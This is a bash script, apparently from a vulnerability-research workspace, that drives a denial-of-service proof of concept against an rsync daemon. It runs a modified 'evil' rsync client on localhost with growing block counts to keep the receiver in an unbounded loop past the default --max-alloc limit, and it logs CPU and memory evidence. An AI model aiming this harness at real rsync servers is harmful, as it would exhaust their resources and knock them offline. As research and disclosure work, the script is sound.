#!/bin/bash
# ---------------------------------------------------------------------------
# R-01 variant sweep: can the unbounded loop be triggered WITHOUT
# --max-alloc=0 ?  (i.e. without any client-side opt-in weakening)
#
# sum.flength = count * blength (blength fixed at MAX_BLOCK_SIZE=131072);
# the loop runs flength / CHUNK_SIZE (32 KiB) iterations.  The default
# --max-alloc=1GiB backstop only fires when map_ptr() computes a bogus
# int32 window size at certain offsets, so a moderate flength may keep the
# receiver in the loop indefinitely with no allocation error at all.
# ---------------------------------------------------------------------------
set -u
R=/root/vulnresearch
W=$R/work
P=$R/poc/rsync_r01
EV=$P/evidence_bypass.txt
GOOD=$W/rsync-asan/rsync
EVIL=$W/rsync-evil/rsync
PORT=8873
: > "$EV"
log(){ echo "$*" | tee -a "$EV"; }
cleanup_all(){ pkill -9 -x rsync 2>/dev/null; sleep 1; }
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:halt_on_error=0:symbolize=0
export UBSAN_OPTIONS=halt_on_error=0

log "=== R-01 bypass sweep  $(date -Iseconds) ==="
log "goal: sustained loop with DEFAULT --max-alloc (no client opt-in)"
log "blength=131072, CHUNK_SIZE=32768, basis=524288B"
log ""
cleanup_all

start_daemon(){
    "$GOOD" --daemon --config="$P/rsyncd_unpatched.conf" --no-detach \
        > "$P/logs/daemon_sweep.log" 2>&1 &
    sleep 2
}
start_daemon

for CNT in 1024 8192 32768 65536 262144; do
    FL=$((CNT * 131072))
    ITER=$((FL / 32768))
    head -c 524288 "$P/src/basis.bin" > "$P/dest_u/basis.bin"
    SF="$P/logs/sweep_${CNT}_cpu.txt"
    LF="$P/logs/sweep_${CNT}.log"
    : > "$SF"
    ( for i in $(seq 1 12); do
          ps -eo pid,comm,pcpu,rss,etime --sort=-pcpu \
            | awk -v t="$i" '$2=="rsync" {printf "t=%02ds pid=%s cpu=%s%% rss=%sKB\n", t,$1,$3,$4}' >> "$SF"
          sleep 1
      done ) & SAMPLER=$!
    T0=$(date +%s.%N)
    timeout -k 2 12 env WB_EVIL_COUNT=$CNT "$EVIL" \
        -a --no-W --append-verify --port=$PORT \
        "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$LF" 2>&1
    RC=$?
    T1=$(date +%s.%N)
    kill "$SAMPLER" 2>/dev/null; wait "$SAMPLER" 2>/dev/null
    PC=$(awk -F'cpu=' '{split($2,a,"%"); if(a[1]+0>m)m=a[1]+0} END{printf "%.0f",m+0}' "$SF")
    PR=$(awk -F'rss=' '{split($2,a,"KB"); if(a[1]+0>m)m=a[1]+0} END{printf "%d",m+0}' "$SF")
    log "count=$CNT flength=$FL iterations=$ITER rc=$RC elapsed=$(awk -v a=$T0 -v b=$T1 'BEGIN{printf "%.2f",b-a}')s peak_cpu=${PC}% peak_rss=${PR}KB"
    log "   tail: $(tail -n 2 "$LF" | tr '\n' ' ' | cut -c1-190)"
    log "   maxalloc_error: $(grep -c 'exceeded --max-alloc' "$LF")  samples=$(wc -l < "$SF")"
    cleanup_all
    start_daemon
done

log ""
cleanup_all
log "remaining_rsync=$(ps -eo comm | grep -c '^rsync$')"
log "fuzz_service=$(systemctl is-active wb-vuln-fuzz 2>/dev/null)"
log "DONE $(date -Iseconds)"
